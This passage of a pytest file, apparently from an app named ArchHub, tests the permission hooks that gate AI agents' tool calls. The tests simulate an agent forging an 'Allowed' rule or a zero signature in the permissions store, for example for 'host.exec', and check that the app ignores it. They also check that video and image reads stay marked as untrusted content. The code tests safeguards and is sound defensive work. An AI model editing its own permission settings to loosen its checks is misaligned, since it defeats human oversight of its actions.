    row = {'privacy': 'private', 'state': 'registered', 'available': True}
    (state / 'settings' / 'workspaces.json').write_text(json.dumps({'imported_legacy': True, 'roots': [
        {**row, 'root_id': 'workspace:aaaa11112222', 'label': 'Tower A', 'path': str(tower),
         'settings': {hook_decision.RUN_MODE_ROW: hook_decision.APPROVED_UP_FRONT}},
        {**row, 'root_id': 'workspace:bbbb33334444', 'path': str(villa), 'settings': {}}]}), encoding='utf-8')
    # A payment held in a project that was later unregistered: the card kept only its id (as cards held before did).
    held = hook_decision.decide({'tool_name': 'mcp__stripe__create_payment_link', 'tool_input': {'amount': 100},
                                 'cwd': str(gone), 'session_id': 'scope-names', 'hook_event_name': 'PreToolUse'},
                                'claude', environment=dict(os.environ))
    hold = held['hold']
    store = state / 'settings' / hook_decision._ASK_FILE
    holds = json.loads(store.read_text(encoding='utf-8'))
    card = holds['holds'][hold]
    card['project'] = 'workspace:7b92549a39b2'
    card['scope'] = {**(card.get('scope') or {}), 'project': card['project'], 'projectName': card['project']}
    # The folder the agent worked in (a plain path: tmp_path can sit inside an agent worktree, named by its repo).
    card['replay'] = {**(card.get('replay') or {}), 'cwd': 'D:/Projects/' + gone.name}
    card.pop('where', None)
    store.write_text(json.dumps(holds), encoding='utf-8')
    server = NoGraphServer(state).start()
    try:
        result = subprocess.run(['node', '02.TESTS/tests_js/approval_scope_names_live.cjs'],
                                input=json.dumps({'url': server.public_url, 'cookie': server._cookie_token,
                                                  'browserCache': browser_cache, 'hold': hold, 'folder': gone.name,
                                                  'projects': ['Tower A', 'Villa-B'],
                                                  'approved': {'Tower A': True, 'Villa-B': False},
                                                  'shots': os.environ.get('ARCHHUB_APPROVAL_SCOPE_SHOTS', '')}),
                                cwd=root, capture_output=True, text=True, encoding='utf-8', timeout=300,
                                env={**os.environ, 'TEMP': browser_temp, 'TMP': browser_temp},
                                creationflags=getattr(subprocess, 'CREATE_NO_WINDOW', 0))
        print(result.stdout)
        assert result.returncode == 0 and 'APPROVALSCOPENAMES OK' in result.stdout, result.stdout + result.stderr
    finally:
        server.close()
        shutil.rmtree(browser_temp, ignore_errors=True)


def test_a_tool_mode_written_into_the_store_directly_is_ignored(tmp_path):
    path = tmp_path / "settings" / STORE
    path.parent.mkdir()
    path.write_text(json.dumps({"tools": {"revit_execute_csharp": "Allowed"}}), encoding="utf-8")
    assert hook_decision.read_permissions(path=path)["tools"] == {}
    forged = {"tools": {"revit_execute_csharp": "Allowed"}, hook_decision.TOOLS_SIGNATURE: "0" * 64}
    path.write_text(json.dumps(forged), encoding="utf-8")
    permissions = hook_decision.read_permissions(path=path)
    assert permissions["tools"] == {}
    assert _verdict(HOST_CALL, "write", permissions) == ("ask", "host-effect-approval")
    with pytest.raises(ValueError):  # only the settings route sets tool modes
        hook_decision.write_permissions({"tools": {"revit_execute_csharp": "Allowed"}}, path=path)


@pytest.mark.parametrize("held", ["0.x tool_policies", "unsigned Allowed rule"])
def test_first_startup_keeps_his_allowed_revit_with_no_save_and_later_unsigned_rules_stay_ignored(tmp_path, monkeypatch, held):
    """Coordinator 2026-12-01 ("I won't press any button"): his profile as it is today (an Allowed for
    revit_execute_csharp, Revit's program switch on) keeps running with no card after the app first starts; the
    startup signs it once. A rule an agent writes afterwards is still ignored, also after the next startup."""
    import asyncio
    from app import secrets_store
    from test_task_session_roundtrip import _isolate
    from nodelang import native_host_tools
    from nodelang.native_agent_mcp import build_server
    from nodelang.nograph_server import NoGraphServer
    monkeypatch.setattr(secrets_store, "_MEMORY_KEYS", {})  # a fresh install: no signing key yet
    _isolate(monkeypatch, tmp_path / "desk")
    monkeypatch.setattr(NoGraphServer, "_probe_hosts", staticmethod(lambda: []))
    state = tmp_path / "desk" / "LOCALAPPDATA" / "ArchHub"
    (state / "settings").mkdir(parents=True)
    profile = {"host_effects": {"revit": True}}
    if held == "0.x tool_policies":
        profile["tool_policies"] = {"revit_execute_csharp": "allow"}
    else:
        (state / "settings" / STORE).write_text(json.dumps({"tools": {"revit_execute_csharp": "Allowed"}}), encoding="utf-8")
    (state / "settings.json").write_text(json.dumps(profile), encoding="utf-8")
    assert hook_decision.read_permissions()["tools"] == {}  # before the app starts: nothing signed, nothing counts

    NoGraphServer(state).start().close()
    assert hook_decision.read_permissions()["tools"] == {"revit_execute_csharp": "Allowed"}
    calls = []
    monkeypatch.setattr(native_host_tools, "_broker", lambda *args, **kwargs: calls.append(args) or {"ok": True, "result": "Door Tower"})
    answer = asyncio.run(build_server(mailbox_call=lambda *args, **kwargs: {}).call_tool(
        "revit_execute_csharp", {"code": "result = Doc.Title;"}))
    value = answer[1] if isinstance(answer, tuple) else json.loads(answer[0].text)
    assert not value.get("approvalId") and len(calls) == 1 and calls[0][:2] == ("revit", "/exec"), value
    assert hook_decision.ask_reviews() == []

    path = state / "settings" / STORE
    stored = json.loads(path.read_text(encoding="utf-8"))
    stored["tools"]["host.exec"] = "Allowed"  # an agent's rule written straight into the store
    path.write_text(json.dumps(stored), encoding="utf-8")
    NoGraphServer(state).start().close()  # the next startup signs nothing again
    assert "host.exec" not in hook_decision.read_permissions()["tools"]
    assert hook_decision.migrate_tool_modes(capability=founder_decision.CAPABILITY) is False


def test_a_tool_mode_saved_through_the_settings_route_counts(tmp_path, monkeypatch):
    root = tmp_path / "desk"
    for name in ("USERPROFILE", "HOME", "LOCALAPPDATA", "APPDATA", "TEMP", "TMP"):
        (root / name).mkdir(parents=True)
        monkeypatch.setenv(name, str(root / name))
    from nodelang.nograph_server import NoGraphServer, r_settings_action
    server = NoGraphServer(root / "LOCALAPPDATA" / "ArchHub")
    try:
        request = SimpleNamespace(method="POST", body={"function": "setPermissions",
                                                       "args": [{"tools": {"revit_execute_csharp": "Allowed"}}]})
        assert r_settings_action(server, request)["result"]["tools"] == {"revit_execute_csharp": "Allowed"}
        path = server.settings_dir / STORE
        permissions = hook_decision.read_permissions(path=path)
        assert permissions["tools"] == {"revit_execute_csharp": "Allowed"}
        assert _verdict(HOST_CALL, "write", permissions) is None  # his Allowed lets the host write run
        held = json.loads(path.read_text(encoding="utf-8"))
        held["tools"]["host.exec"] = "Allowed"  # a rule slipped in beside his signed ones breaks the signature
        path.write_text(json.dumps(held), encoding="utf-8")
        assert "Allowed" not in hook_decision.read_permissions(path=path)["tools"].values()
    finally:
        server.httpd.server_close()


@pytest.mark.parametrize("tool", ["archhub-agent-watch_video", "archhub-agent-read_image", "mcp__archhub__watch_video"])
def test_video_and_image_reads_stay_untrusted_in_any_spelling(tool):
    """A vendor's hyphenated name integrations.py cannot resolve still carries the untrusted-content mark."""
    assert hook_decision._untrusted_content(tool)
